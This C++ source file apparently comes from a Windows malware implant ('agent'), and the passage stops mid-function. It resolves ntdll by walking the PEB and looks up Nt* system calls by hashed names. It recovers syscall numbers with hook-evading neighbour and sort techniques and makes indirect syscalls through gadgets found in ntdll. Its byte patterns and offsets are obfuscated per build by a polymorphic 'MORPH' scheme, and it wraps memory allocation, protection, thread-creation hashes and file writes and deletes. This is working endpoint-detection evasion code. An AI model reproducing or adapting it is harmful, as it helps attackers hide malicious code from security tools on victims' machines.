#include "agent.h"

#if __has_include("morph_rt.inc")
#include "morph_rt.inc"
#endif
#ifndef MORPH_RT_KIND
#define MORPH_RT_K0 0x51A3C70Du
#define MORPH_RT_K1 0x2B19E6F5u
#define MORPH_RT_K2 0x6D0F4A1Bu
#define MORPH_RT_KIND 0
#define MORPH_RT_PREF 0
#define MORPH_RT_DECOY 0
#endif
#ifndef MORPH_RT_DECOY
#define MORPH_RT_DECOY 0
#endif
#ifndef MORPH_OEP_MAGIC
#define MORPH_OEP_MAGIC 0x31444F43u
#endif
#ifndef MORPH_H_KIND
#define MORPH_H_KIND 0
#define MORPH_H_INIT 5381u
#define MORPH_H_NTDLL 0x22D3B5EDu
#define MORPH_GX 0x5Au
#define MORPH_G0 0x55u
#define MORPH_G1 0x5Fu
#define MORPH_G2 0x99u
#define MORPH_IX 0x3Cu
#define MORPH_I0 0xC3u
#define MORPH_I1 0xEFu
#define MORPH_I2 0xFFu
#define MORPH_SX 0x69u
#define MORPH_S0 0x25u
#define MORPH_S1 0xE2u
#define MORPH_S2 0xB8u
#define MORPH_S3 0xD1u
#define H_NtAllocateVirtualMemory 0x6793C34Cu
#define H_NtFreeVirtualMemory 0x471AA7E9u
#define H_NtProtectVirtualMemory 0x082962C8u
#define H_NtDelayExecution 0x0A49084Au
#define H_NtWaitForSingleObject 0x4C6DC63Cu
#define H_NtClose 0x8B8E133Du
#define H_NtTerminateProcess 0x1703AB2Fu
#define H_NtCreateFile 0x15A5ECDBu
#define H_NtReadFile 0x2E979AE3u
#define H_NtWriteFile 0xD69326B2u
#define H_NtQueryAttributesFile 0x8810A944u
#define H_NtSetInformationFile 0x6E88B479u
#define H_NtQueryInformationFile 0x4725F863u
#define H_NtWriteVirtualMemory 0x95F3A792u
#define H_NtCreateThreadEx 0xCB0C2130u
#endif
#ifndef MORPH_OK
#define MORPH_OK 0u
#define MORPH_GS 0x60u
#define MORPH_TEB 0x30u
#define MORPH_TEBPEB 0x60u
#define MORPH_OFF_LDR 0x18u
#define MORPH_OFF_LIST 0x10u
#define MORPH_OFF_BASE 0x30u
#define MORPH_OFF_NAME 0x58u
#define MORPH_OFF_WALK 0u
#define MORPH_OFF_IMG 0x10u
#define MORPH_PEB_VIA 0
#define MORPH_NAME_LEAF 0
#define MORPH_EXP_KIND 0
#define MORPH_EXP_STRIDE 1
#define MORPH_SSN_KIND 0
#define MORPH_SSN_SPAN 16
#define MORPH_SSN_STEP 32
#define MORPH_SCAN_KIND 0
#define MORPH_SCAN_HIT 0
#define MORPH_GATE_KIND 0
#endif

#include <cstring>
#include <string>
#include <vector>

extern "C" void smap_set_invoke(void* target, void* gadget);
extern "C" void smap_invoke(void);
extern "C" void smap_set_ssn(unsigned ssn);
extern "C" void smap_set_gate(void* gate);
extern "C" void smap_syscall(void);

#ifdef __GNUC__
#define AGENT_USED __attribute__((used))
#else
#define AGENT_USED
#endif

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((LONG)(s)) >= 0)
#endif
#ifndef NTAPI
#define NTAPI __stdcall
#endif
#ifndef OBJ_CASE_INSENSITIVE
#define OBJ_CASE_INSENSITIVE 0x00000040
#endif
#ifndef FILE_SYNCHRONOUS_IO_NONALERT
#define FILE_SYNCHRONOUS_IO_NONALERT 0x00000020
#endif
#ifndef FILE_NON_DIRECTORY_FILE
#define FILE_NON_DIRECTORY_FILE 0x00000040
#endif
#ifndef FILE_DIRECTORY_FILE
#define FILE_DIRECTORY_FILE 0x00000001
#endif
#ifndef FILE_SEQUENTIAL_ONLY
#define FILE_SEQUENTIAL_ONLY 0x00000004
#endif
#ifndef FILE_OPEN
#define FILE_OPEN 1
#endif
#ifndef FILE_OPEN_IF
#define FILE_OPEN_IF 3
#endif
#ifndef FILE_OVERWRITE_IF
#define FILE_OVERWRITE_IF 5
#endif
#ifndef FileDispositionInformation
#define FileDispositionInformation 13
#endif
#ifndef FileStandardInformation
#define FileStandardInformation 5
#endif

namespace {

struct UniStr {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
};

struct ObjAttr {
    ULONG Length;
    HANDLE RootDirectory;
    UniStr* ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
};

struct IoSb {
    union {
        LONG Status;
        PVOID Pointer;
    };
    ULONG_PTR Information;
};

struct FileBasic {
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    ULONG FileAttributes;
};

void init_oa(ObjAttr& oa, UniStr& us, std::wstring& path) {
    us.Buffer = path.data();
    us.Length = static_cast<USHORT>(path.size() * sizeof(wchar_t));
    us.MaximumLength = us.Length;
    oa.Length = sizeof(ObjAttr);
    oa.RootDirectory = nullptr;
    oa.ObjectName = &us;
    oa.Attributes = OBJ_CASE_INSENSITIVE;
    oa.SecurityDescriptor = nullptr;
    oa.SecurityQualityOfService = nullptr;
}

static_assert(sizeof(UniStr) == 16, "UNICODE_STRING x64");
static_assert(sizeof(ObjAttr) == 48, "OBJECT_ATTRIBUTES x64");

uint32_t name_hash(const char* s) {
    uint32_t h = MORPH_H_INIT;
#if MORPH_H_KIND == 1
    while (*s) {
        h = static_cast<uint32_t>(*s++) + (h << 6) + (h << 16) - h;
    }
#elif MORPH_H_KIND == 2
    while (*s) {
        h ^= static_cast<uint32_t>(static_cast<unsigned char>(*s++));
        h *= 16777619u;
    }
#elif MORPH_H_KIND == 3
    while (*s) {
        h ^= static_cast<uint32_t>(static_cast<unsigned char>(*s++));
        h = (h << 7) | (h >> 25);
        h += 0x9E3779B9u;
    }
#else
    while (*s) {
        h = (h << 5) + h + static_cast<unsigned char>(*s++);
    }
#endif
    return h ? h : 1u;
}

uint32_t name_hash_w(const wchar_t* s, int n) {
    uint32_t h = MORPH_H_INIT;
    for (int i = 0; i < n; ++i) {
        wchar_t c = s[i];
        if (c >= L'A' && c <= L'Z') {
            c = static_cast<wchar_t>(c - L'A' + L'a');
        }
        if (c > 0x7F) {
            return 0;
        }
        const auto b = static_cast<unsigned char>(c);
#if MORPH_H_KIND == 1
        h = static_cast<uint32_t>(b) + (h << 6) + (h << 16) - h;
#elif MORPH_H_KIND == 2
        h ^= static_cast<uint32_t>(b);
        h *= 16777619u;
#elif MORPH_H_KIND == 3
        h ^= static_cast<uint32_t>(b);
        h = (h << 7) | (h >> 25);
        h += 0x9E3779B9u;
#else
        h = (h << 5) + h + b;
#endif
    }
    return h ? h : 1u;
}

uint32_t moff(uint32_t enc) {
    return enc ^ static_cast<uint32_t>(MORPH_OK);
}

uint8_t* read_peb() {
#if MORPH_PEB_VIA == 1
    auto* teb = reinterpret_cast<uint8_t*>(__readgsqword(moff(MORPH_TEB)));
    if (!teb) {
        return nullptr;
    }
    return *reinterpret_cast<uint8_t**>(teb + moff(MORPH_TEBPEB));
#else
    return reinterpret_cast<uint8_t*>(__readgsqword(moff(MORPH_GS)));
#endif
}

const wchar_t* wleaf(const wchar_t* n, int wn, int* out_n) {
    const wchar_t* leaf = n;
    int ln = wn;
    for (int i = 0; i < wn; ++i) {
        if (n[i] == L'\\' || n[i] == L'/') {
            leaf = n + i + 1;
            ln = wn - (i + 1);
        }
    }
    *out_n = ln;
    return leaf;
}

bool name_is_ntdll(const UniStr* name) {
    if (!name || !name->Buffer || name->Length < 10) {
        return false;
    }
    const int wn = static_cast<int>(name->Length / sizeof(wchar_t));
#if MORPH_NAME_LEAF
    int ln = 0;
    const wchar_t* leaf = wleaf(name->Buffer, wn, &ln);
    return ln >= 5 && name_hash_w(leaf, ln) == MORPH_H_NTDLL;
#else
    return wn >= 5 && name_hash_w(name->Buffer, wn) == MORPH_H_NTDLL;
#endif
}

void* ntdll_base() {
    uint8_t* peb = read_peb();
    if (!peb) {
        return nullptr;
    }
    auto* ldr = *reinterpret_cast<uint8_t**>(peb + moff(MORPH_OFF_LDR));
    if (!ldr) {
        return nullptr;
    }
    uint8_t* head = ldr + moff(MORPH_OFF_LIST);
    const size_t walk = moff(MORPH_OFF_WALK);
    uint8_t* cur = *reinterpret_cast<uint8_t**>(head + walk);
    for (int guard = 0; cur && cur != head && guard < 384; ++guard) {
        void* base = *reinterpret_cast<void**>(cur + moff(MORPH_OFF_BASE));
        auto* name = reinterpret_cast<UniStr*>(cur + moff(MORPH_OFF_NAME));
        if (base && name_is_ntdll(name)) {
            return base;
        }
        cur = *reinterpret_cast<uint8_t**>(cur + walk);
    }
    return nullptr;
}

void* find_bytes(uint8_t* base, uint8_t b0, uint8_t b1, uint8_t b2) {
    if (!base) {
        return nullptr;
    }
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return nullptr;
    }
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    auto* sec = IMAGE_FIRST_SECTION(nt);
    const WORD nsec = nt->FileHeader.NumberOfSections;
    const DWORD start = (MORPH_RT_K2 >> 8) & 0x3F;
    const int want = MORPH_SCAN_HIT;
    int seen = 0;
    for (WORD s = 0; s < nsec; ++s) {
        if (!(sec[s].Characteristics & IMAGE_SCN_MEM_EXECUTE)) {
            continue;
        }
        DWORD n = sec[s].Misc.VirtualSize;
        if (n < 4 || n > 8 * 1024 * 1024) {
            continue;
        }
        uint8_t* p = base + sec[s].VirtualAddress;
        const DWORD span = n - 2;
        for (DWORD k = 0; k < span; ++k) {
#if MORPH_SCAN_KIND == 1
            const DWORD i = (span - 1 - ((k + start) % span));
#else
            const DWORD i = (k + start) % span;
#endif
            if (p[i] == b0 && p[i + 1] == b1 && p[i + 2] == b2) {
                if (seen++ >= want) {
                    return p + i;
                }
            }
        }
#if MORPH_SCAN_KIND == 2
        break;
#endif
    }
    return nullptr;
}

void* find_gadget(uint8_t* base) {
    const uint8_t i0 = static_cast<uint8_t>(MORPH_I0 ^ MORPH_IX);
    const uint8_t i1 = static_cast<uint8_t>(MORPH_I1 ^ MORPH_IX);
    const uint8_t i2 = static_cast<uint8_t>(MORPH_I2 ^ MORPH_IX);
    return find_bytes(base, i0, i1, i2);
}

void* find_sc_gate(uint8_t* base) {
    const uint8_t g0 = static_cast<uint8_t>(MORPH_G0 ^ MORPH_GX);
    const uint8_t g1 = static_cast<uint8_t>(MORPH_G1 ^ MORPH_GX);
    const uint8_t g2 = static_cast<uint8_t>(MORPH_G2 ^ MORPH_GX);
    return find_bytes(base, g0, g1, g2);
}

void* gate_in_stub(uint8_t* fn) {
    if (!fn) {
        return nullptr;
    }
    const uint8_t g0 = static_cast<uint8_t>(MORPH_G0 ^ MORPH_GX);
    const uint8_t g1 = static_cast<uint8_t>(MORPH_G1 ^ MORPH_GX);
    const uint8_t g2 = static_cast<uint8_t>(MORPH_G2 ^ MORPH_GX);
    for (int i = 0; i < 28; ++i) {
        if (fn[i] == g0 && fn[i + 1] == g1 && fn[i + 2] == g2) {
            return fn + i;
        }
    }
    return nullptr;
}

bool export_tables(uint8_t* p, IMAGE_EXPORT_DIRECTORY** exp, DWORD** names, WORD** ords, DWORD** funcs,
    DWORD* exp_rva, DWORD* exp_sz) {
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(p);
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(p + dos->e_lfanew);
    *exp_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    *exp_sz = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (!*exp_rva) {
        return false;
    }
    *exp = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(p + *exp_rva);
    *names = reinterpret_cast<DWORD*>(p + (*exp)->AddressOfNames);
    *ords = reinterpret_cast<WORD*>(p + (*exp)->AddressOfNameOrdinals);
    *funcs = reinterpret_cast<DWORD*>(p + (*exp)->AddressOfFunctions);
    return true;
}

bool export_forwarded(DWORD rva, DWORD exp_rva, DWORD exp_sz) {
    return exp_sz && rva >= exp_rva && rva < exp_rva + exp_sz;
}

void* resolve_hash(void* base, uint32_t hash) {
    auto* p = static_cast<uint8_t*>(base);
    IMAGE_EXPORT_DIRECTORY* exp = nullptr;
    DWORD* names = nullptr;
    WORD* ords = nullptr;
    DWORD* funcs = nullptr;
    DWORD exp_rva = 0;
    DWORD exp_sz = 0;
    if (!export_tables(p, &exp, &names, &ords, &funcs, &exp_rva, &exp_sz)) {
        return nullptr;
    }
    const DWORD n = exp->NumberOfNames;
    if (!n || n > 8192) {
        return nullptr;
    }
#if MORPH_EXP_KIND == 1
    for (DWORD k = n; k-- > 0;) {
        const DWORD fr = funcs[ords[k]];
        if (export_forwarded(fr, exp_rva, exp_sz)) {
            continue;
        }
        if (name_hash(reinterpret_cast<const char*>(p + names[k])) == hash) {
            return p + fr;
        }
    }
#elif MORPH_EXP_KIND == 2
    DWORD stride = static_cast<DWORD>(MORPH_EXP_STRIDE) | 1u;
    auto g = [](DWORD a, DWORD b) {
        while (b) {
            const DWORD t = a % b;
            a = b;
            b = t;
        }
        return a;
    };
    while (stride > 1 && g(stride, n) != 1) {
        stride += 2;
    }
    const DWORD start = (MORPH_RT_K1 ^ hash) % n;
    for (DWORD k = 0; k < n; ++k) {
        const DWORD i = (start + k * stride) % n;
        const DWORD fr = funcs[ords[i]];
        if (export_forwarded(fr, exp_rva, exp_sz)) {
            continue;
        }
        if (name_hash(reinterpret_cast<const char*>(p + names[i])) == hash) {
            return p + fr;
        }
    }
#else
    for (DWORD i = 0; i < n; ++i) {
        const DWORD fr = funcs[ords[i]];
        if (export_forwarded(fr, exp_rva, exp_sz)) {
            continue;
        }
        if (name_hash(reinterpret_cast<const char*>(p + names[i])) == hash) {
            return p + fr;
        }
    }
#endif
    return nullptr;
}

bool ssn_prefix(const uint8_t* p) {
    return p && (p[0] ^ MORPH_SX) == MORPH_S0 && (p[1] ^ MORPH_SX) == MORPH_S1
        && (p[2] ^ MORPH_SX) == MORPH_S2 && (p[3] ^ MORPH_SX) == MORPH_S3;
}

int ssn_imm(const uint8_t* p) {
    return static_cast<int>(*reinterpret_cast<const uint32_t*>(p + 4));
}

bool stub_hooked(const uint8_t* p) {
    if (!p) {
        return true;
    }
    if (p[0] == 0xE9 || p[0] == 0xE8) {
        return true;
    }
    if (p[0] == 0xFF && (p[1] == 0x25 || p[1] == 0x15)) {
        return true;
    }
    if (p[0] == 0x48 && p[1] == 0xB8) {
        return true;
    }
    return false;
}

int try_ssn_at(uint8_t* p) {
    if (!p) {
        return -1;
    }
#if MORPH_SSN_KIND == 2
    if (stub_hooked(p)) {
        return -1;
    }
#endif
    if (ssn_prefix(p)) {
        return ssn_imm(p);
    }
    return -1;
}

int extract_ssn_halo(uint8_t* stub) {
    int s = try_ssn_at(stub);
    if (s >= 0) {
        return s;
    }
    const int step = MORPH_SSN_STEP;
    const int span = MORPH_SSN_SPAN;
    for (int d = 1; d <= span; ++d) {
        s = try_ssn_at(stub + d * step);
        if (s >= 0) {
            return s - (d * step) / 32;
        }
        s = try_ssn_at(stub - d * step);
        if (s >= 0) {
            return s + (d * step) / 32;
        }
    }
    return -1;
}

int extract_ssn_scan(uint8_t* stub) {
    if (!stub) {
        return -1;
    }
    const int rad = MORPH_SSN_SPAN * 16;
    for (int d = 0; d <= rad; d += 4) {
        if (ssn_prefix(stub + d)) {
            const int s = ssn_imm(stub + d);
            return d >= 32 ? s - d / 32 : s;
        }
        if (d && ssn_prefix(stub - d)) {
            const int s = ssn_imm(stub - d);
            return d >= 32 ? s + d / 32 : s;
        }
    }
    return -1;
}

int extract_ssn_sorted(uint8_t* ntdll, uint8_t* stub) {
    if (!ntdll || !stub) {
        return -1;
    }
    IMAGE_EXPORT_DIRECTORY* exp = nullptr;
    DWORD* names = nullptr;
    WORD* ords = nullptr;
    DWORD* funcs = nullptr;
    DWORD exp_rva = 0;
    DWORD exp_sz = 0;
    if (!export_tables(ntdll, &exp, &names, &ords, &funcs, &exp_rva, &exp_sz)) {
        return -1;
    }
    const DWORD n = exp->NumberOfNames;
    if (!n || n > 8192) {
        return -1;
    }
    uint32_t rvas[768];
    unsigned nr = 0;
    for (DWORD i = 0; i < n && nr < 768; ++i) {
        const char* nm = reinterpret_cast<const char*>(ntdll + names[i]);
        if (nm[0] != 'Z' || nm[1] != 'w') {
            continue;
        }
        const DWORD fr = funcs[ords[i]];
        if (!fr || export_forwarded(fr, exp_rva, exp_sz)) {
            continue;
        }
        rvas[nr++] = fr;
    }
    if (nr < 8) {
        return -1;
    }
    for (unsigned i = 1; i < nr; ++i) {
        const uint32_t v = rvas[i];
        unsigned j = i;
        while (j && rvas[j - 1] > v) {
            rvas[j] = rvas[j - 1];
            --j;
        }
        rvas[j] = v;
    }
    unsigned w = 1;
    for (unsigned i = 1; i < nr; ++i) {
        if (rvas[i] != rvas[w - 1]) {
            rvas[w++] = rvas[i];
        }
    }
    const uint32_t want = static_cast<uint32_t>(stub - ntdll);
    for (unsigned i = 0; i < w; ++i) {
        if (rvas[i] == want) {
            return static_cast<int>(i);
        }
    }
    return -1;
}

int extract_ssn(uint8_t* stub, uint8_t* ntdll) {
    if (!stub) {
        return -1;
    }
    const int direct = try_ssn_at(stub);
    if (direct >= 0) {
        return direct;
    }
#if MORPH_SSN_KIND == 1
    int s = extract_ssn_sorted(ntdll, stub);
    if (s >= 0) {
        return s;
    }
    return extract_ssn_halo(stub);
#elif MORPH_SSN_KIND == 3
    int s = extract_ssn_scan(stub);
    if (s >= 0) {
        return s;
    }
    return extract_ssn_sorted(ntdll, stub);
#else
    int s = extract_ssn_halo(stub);
    if (s >= 0) {
        return s;
    }
    return extract_ssn_sorted(ntdll, stub);
#endif
}

struct SysState {
    void* ntdll = nullptr;
    void* gadget = nullptr;
    void* scgate = nullptr;
    bool ready = false;
};

SysState& state() {
    static SysState s;
    return s;
}

bool ensure_sys() {
    auto& st = state();
    if (st.ready) {
        return st.ntdll != nullptr;
    }
    st.ntdll = ntdll_base();
    st.ready = true;
    return st.ntdll != nullptr;
}

void* ensure_gadget() {
    auto& st = state();
    if (!st.gadget && st.ntdll) {
        st.gadget = find_gadget(static_cast<uint8_t*>(st.ntdll));
    }
    return st.gadget;
}

void* ensure_sc_gate() {
    auto& st = state();
    if (!st.scgate && st.ntdll) {
        st.scgate = find_sc_gate(static_cast<uint8_t*>(st.ntdll));
    }
    return st.scgate;
}

void* nt_tramp(void* fn) {
    if (!fn) {
        return nullptr;
    }
    const int ssn = extract_ssn(static_cast<uint8_t*>(fn), static_cast<uint8_t*>(state().ntdll));
    void* gate = nullptr;
#if MORPH_GATE_KIND == 1
    gate = gate_in_stub(static_cast<uint8_t*>(fn));
#endif
    if (!gate) {
        gate = ensure_sc_gate();
    }
    if (ssn >= 0 && gate) {
        smap_set_ssn(static_cast<unsigned>(ssn));
        smap_set_gate(gate);
        return reinterpret_cast<void*>(smap_syscall);
    }
    if (ssn >= 0) {
        smap_set_ssn(static_cast<unsigned>(ssn));
        smap_set_gate(nullptr);
        return reinterpret_cast<void*>(smap_syscall);
    }
    void* gadget = ensure_gadget();
    if (gadget) {
        smap_set_invoke(fn, gadget);
        return reinterpret_cast<void*>(smap_invoke);
    }
    return fn;
}

template <typename Fn, typename... Args>
LONG nt_call(uint32_t hash, Args... args) {
    if (!ensure_sys()) {
        return static_cast<LONG>(0xC0000001);
    }
    void* fn = resolve_hash(state().ntdll, hash);
    void* tramp = nt_tramp(fn);
    if (!tramp) {
        return static_cast<LONG>(0xC0000001);
    }
    return reinterpret_cast<Fn>(tramp)(args...);
}

using NtAlloc_t = LONG(NTAPI*)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
using NtFree_t = LONG(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG);
using NtProtect_t = LONG(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
using NtDelay_t = LONG(NTAPI*)(BOOLEAN, PLARGE_INTEGER);
using NtWait_t = LONG(NTAPI*)(HANDLE, BOOLEAN, PLARGE_INTEGER);
using NtClose_t = LONG(NTAPI*)(HANDLE);
using NtTerm_t = LONG(NTAPI*)(HANDLE, LONG);
using NtCreateFile_t = LONG(NTAPI*)(PHANDLE, ACCESS_MASK, ObjAttr*, IoSb*, PLARGE_INTEGER,
    ULONG, ULONG, ULONG, ULONG, PVOID, ULONG);
using NtReadFile_t = LONG(NTAPI*)(HANDLE, HANDLE, PVOID, PVOID, IoSb*, PVOID, ULONG, PLARGE_INTEGER, PULONG);
using NtWriteFile_t = LONG(NTAPI*)(HANDLE, HANDLE, PVOID, PVOID, IoSb*, PVOID, ULONG, PLARGE_INTEGER, PULONG);
using NtQueryAttr_t = LONG(NTAPI*)(ObjAttr*, FileBasic*);
using NtSetInfo_t = LONG(NTAPI*)(HANDLE, IoSb*, PVOID, ULONG, ULONG);
using NtQueryInfo_t = LONG(NTAPI*)(HANDLE, IoSb*, PVOID, ULONG, ULONG);

HANDLE nt_proc() {
    return reinterpret_cast<HANDLE>(static_cast<LONG_PTR>(-1));
}

bool to_nt_path(const char* src, std::wstring& out) {
    std::wstring w = utf8_to_wide(src ? src : "");
    if (w.empty()) {
        return false;
    }
    for (auto& c : w) {
        if (c == L'/') {
            c = L'\\';
        }
    }
    if (w.rfind(L"\\??\\", 0) == 0) {
        out = w;
        return true;
    }
    if (w.size() >= 2 && w[1] == L':') {
        out = L"\\??\\" + w;
        return true;
    }
    return false;
}

HANDLE open_file(const char* path, ACCESS_MASK access, ULONG disp, ULONG opts) {
    std::wstring nt;
    if (!to_nt_path(path, nt)) {
        return nullptr;
    }
    ObjAttr oa{};
    UniStr us{};
    init_oa(oa, us, nt);
    IoSb iosb{};
    HANDLE h = nullptr;
    LONG st = nt_call<NtCreateFile_t>(H_NtCreateFile, &h, access | SYNCHRONIZE, &oa, &iosb, nullptr,
        FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, disp,
        opts | FILE_SYNCHRONOUS_IO_NONALERT, nullptr, 0);
    if (!NT_SUCCESS(st)) {
        return nullptr;
    }
    return h;
}

}  // namespace

bool sys_ready() {
    return ensure_sys();
}

void sys_refresh() {
    auto& st = state();
    st.ntdll = nullptr;
    st.gadget = nullptr;
    st.scgate = nullptr;
    st.ready = false;
    ensure_sys();
}

void* sys_ntdll_fn(uint32_t hash) {
    if (!ensure_sys()) {
        return nullptr;
    }
    return resolve_hash(state().ntdll, hash);
}

void* sys_nt_tramp(void* fn) {
    if (!ensure_sys()) {
        return nullptr;
    }
    return nt_tramp(fn);
}

void sys_sleep_ms(DWORD ms) {
    LARGE_INTEGER li{};
    li.QuadPart = -static_cast<LONGLONG>(ms) * 10000LL;
    (void)nt_call<NtDelay_t>(H_NtDelayExecution, FALSE, &li);
}

LONG sys_alloc(void** p, size_t n, ULONG prot) {
    PVOID base = nullptr;
    SIZE_T sz = n;
    LONG st = nt_call<NtAlloc_t>(H_NtAllocateVirtualMemory, nt_proc(), &base, 0, &sz,
        MEM_COMMIT | MEM_RESERVE, prot);
    if (NT_SUCCESS(st)) {
        *p = base;
    }
    return st;
}

LONG sys_protect(void* p, size_t n, ULONG prot, ULONG* oldp) {
    PVOID base = p;
    SIZE_T sz = n;
    ULONG old = 0;
    LONG st = nt_call<NtProtect_t>(H_NtProtectVirtualMemory, nt_proc(), &base, &sz, prot, &old);
    if (oldp) {
        *oldp = old;
    }
    return st;
}

LONG sys_free(void* p) {
    PVOID base = p;
    SIZE_T sz = 0;
    return nt_call<NtFree_t>(H_NtFreeVirtualMemory, nt_proc(), &base, &sz, MEM_RELEASE);
}

LONG sys_wait(HANDLE h, DWORD ms) {
    LARGE_INTEGER li{};
    PLARGE_INTEGER pli = nullptr;
    if (ms != INFINITE) {
        li.QuadPart = -static_cast<LONGLONG>(ms) * 10000LL;
        pli = &li;
    }
    return nt_call<NtWait_t>(H_NtWaitForSingleObject, h, FALSE, pli);
}

LONG sys_close(HANDLE h) {
    if (!h || h == INVALID_HANDLE_VALUE) {
        return 0;
    }
    return nt_call<NtClose_t>(H_NtClose, h);
}

LONG sys_terminate(HANDLE h, ULONG code) {
    return nt_call<NtTerm_t>(H_NtTerminateProcess, h, static_cast<LONG>(code));
}

bool sys_is_dir(const char* path) {
    std::wstring nt;
    if (!to_nt_path(path, nt)) {
        return false;
    }
    ObjAttr oa{};
    UniStr us{};
    init_oa(oa, us, nt);
    FileBasic fbi{};
    LONG st = nt_call<NtQueryAttr_t>(H_NtQueryAttributesFile, &oa, &fbi);
    if (!NT_SUCCESS(st)) {
        return false;
    }
    return (fbi.FileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
}

bool sys_mkdir(const char* path) {
    if (!path || !*path) {
        return false;
    }
    if (sys_is_dir(path)) {
        return true;
    }
    HANDLE h = open_file(path, FILE_LIST_DIRECTORY | FILE_ADD_SUBDIRECTORY | SYNCHRONIZE,
        FILE_OPEN_IF, FILE_DIRECTORY_FILE);
    if (!h) {
        return false;
    }
    sys_close(h);
    return sys_is_dir(path);
}

bool sys_delete_file(const char* path) {
    HANDLE h = open_file(path, DELETE | SYNCHRONIZE, FILE_OPEN, FILE_NON_DIRECTORY_FILE);
    if (!h) {
        return false;
    }
    IoSb iosb{};
    BOOLEAN del = TRUE;
    LONG st = nt_call<NtSetInfo_t>(H_NtSetInformationFile, h, &iosb, &del, sizeof(del),
        FileDispositionInformation);
    sys_close(h);
    return NT_SUCCESS(st);
}

bool sys_write_file(const char* path, const void* data, size_t len) {
    if (!path || !data || len == 0) {
        return false;
    }
    HANDLE out = open_file(path, GENERIC_WRITE | SYNCHRONIZE, FILE_OVERWRITE_IF,
        FILE_NON_DIRECTORY_FILE | FILE_SEQUENTIAL_ONLY);
    if (!out) {
        return false;
    }
    const auto* p = static_cast<const char*>(data);
    LARGE_INTEGER off{};
    bool ok = true;
    while (len > 0) {
        ULONG chunk = len > 64 * 1024 ? 64 * 1024 : static_cast<ULONG>(len);
        IoSb wsb{};
        LONG st = nt_call<NtWriteFile_t>(H_NtWriteFile, out, nullptr, nullptr, nullptr, &wsb,
            const_cast<char*>(p), chunk, &off, nullptr);
        if (!NT_SUCCESS(st) || wsb.Information != chunk) {
            ok = false;
            break;
        }
        p += chunk;
        len -= chunk;
        off.QuadPart += chunk;
    }
    sys_close(out);
    return ok;
}

bool sys_copy_file(const char* src, const char* dst) {
    HANDLE in = open_file(src, GENERIC_READ | SYNCHRONIZE, FILE_OPEN, FILE_NON_DIRECTORY_FILE | FILE_SEQUENTIAL_ONLY);
    if (!in) {
        return false;
    }
    HANDLE out = open_file(dst, GENERIC_WRITE | SYNCHRONIZE, FILE_OVERWRITE_IF,
        FILE_NON_DIRECTORY_FILE | FILE_SEQUENTIAL_ONLY);
    if (!out) {
        sys_close(in);
        return false;
    }
    IoSb iosb{};
    struct {
        LARGE_INTEGER Alloc;
        LARGE_INTEGER End;
        ULONG Links;
        BOOLEAN DeletePending;
        BOOLEAN Directory;
    } stdi{};
    nt_call<NtQueryInfo_t>(H_NtQueryInformationFile, in, &iosb, &stdi, sizeof(stdi), FileStandardInformation);
    std::vector<char> buf(64 * 1024);
    LARGE_INTEGER off{};
    bool ok = true;
    for (;;) {
        iosb = {};
        LONG st = nt_call<NtReadFile_t>(H_NtReadFile, in, nullptr, nullptr, nullptr, &iosb,
            buf.data(), static_cast<ULONG>(buf.size()), &off, nullptr);
        ULONG got = static_cast<ULONG>(iosb.Information);
        if (!NT_SUCCESS(st) || got == 0) {
            if (st == static_cast<LONG>(0x80000006) || got == 0) {
                break;
            }
            ok = false;
            break;
        }
        IoSb wsb{};
        st = nt_call<NtWriteFile_t>(H_NtWriteFile, out, nullptr, nullptr, nullptr, &wsb,
            buf.data(), got, &off, nullptr);
        if (!NT_SUCCESS(st) || wsb.Information != got) {
            ok = false;
            break;
        }
        off.QuadPart += got;
    }
    sys_close(in);
    sys_close(out);
    return ok;
}

namespace {

unsigned morph_rol32(unsigned v, unsigned rot) {
    rot &= 31u;
    if (rot == 0) {
        return v;
    }
    return (v << rot) | (v >> (32u - rot));
}

unsigned morph_ror32(unsigned v, unsigned rot) {
    rot &= 31u;
    if (rot == 0) {
        return v;
    }
    return (v >> rot) | (v << (32u - rot));
}

unsigned morph_expect_impl(unsigned seed, unsigned tick) {
#if MORPH_RT_KIND == 1
    unsigned a = seed + MORPH_RT_K0;
    unsigned b = tick ^ MORPH_RT_K1;
    unsigned rot = 2u + ((seed >> 2) & 15u);
    a ^= b;
    a = morph_ror32(a, rot);
    a += (tick >> 3) & 0x3Fu;
    a ^= seed * MORPH_RT_K2;
    return a;
#elif MORPH_RT_KIND == 2
    unsigned a = ~(seed ^ MORPH_RT_K0);
    unsigned b = tick + MORPH_RT_K1;
    unsigned rot = 1u + ((tick >> 4) & 15u);
    a += b;
    a = morph_rol32(a, rot);
    a ^= (seed >> 5) + MORPH_RT_K2;
    return a;
#elif MORPH_RT_KIND == 3
    unsigned a = seed ^ MORPH_RT_K0;
    unsigned b = tick + MORPH_RT_K1;
    unsigned rot = 3u + (seed & 7u);
    a -= b;
    a = morph_rol32(a, rot);
    a ^= (tick * MORPH_RT_K2) + seed;
    return a;
#elif MORPH_RT_KIND == 4
    unsigned a = seed + tick + MORPH_RT_K0;
    unsigned b = MORPH_RT_K1 ^ (tick >> 2);
    unsigned rot = 5u + (seed & 7u);
    a ^= b;
    a += MORPH_RT_K2;
    a = morph_ror32(a, rot);
    return a;
#else
    unsigned a = seed ^ MORPH_RT_K0;
    unsigned b = tick * MORPH_RT_K1 + 1u;
    unsigned rot = 1u + ((seed >> 3) & 31u);
